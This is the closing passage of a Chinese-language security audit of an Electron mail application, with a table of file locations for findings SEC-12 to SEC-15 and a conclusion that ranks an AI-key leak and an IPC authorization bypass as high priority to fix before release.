| SEC-12 | `src/shared/aiPrivacy.ts:42,52,57`；`src/renderer/pages/SettingsPage.tsx:313-317,460-462`；`src/renderer/pages/MigrationPage.tsx:62-67`；`src/main/security/vault.ts` |
| SEC-13 | `src/main/adapters/pop3/Pop3Client.ts:111-130` |
| SEC-14 | `src/renderer/App.tsx`；`src/renderer/lib/mock-data.ts`；`src/main/index.ts:141-151,275-326`；`dist/assets/index-*.js`（构建产物命中演示字符串） |
| SEC-15 | `src/main/index.ts:344-377`（初始化失败捕获）；全仓未发现 `db.close()` |

---

**审查结论**：项目已有良好的 Electron 隔离与若干安全基线，但 SEC-01（AI Key 可外带）和 SEC-02/03（IPC 授权/设置绕过）构成现实的高危攻击链，SEC-04/05/06 分别涉及用户隐私、供应链与传输安全。建议先完成 4.1 节 P0/P1 修复并补充对应安全测试，再继续功能开发或对外发布。
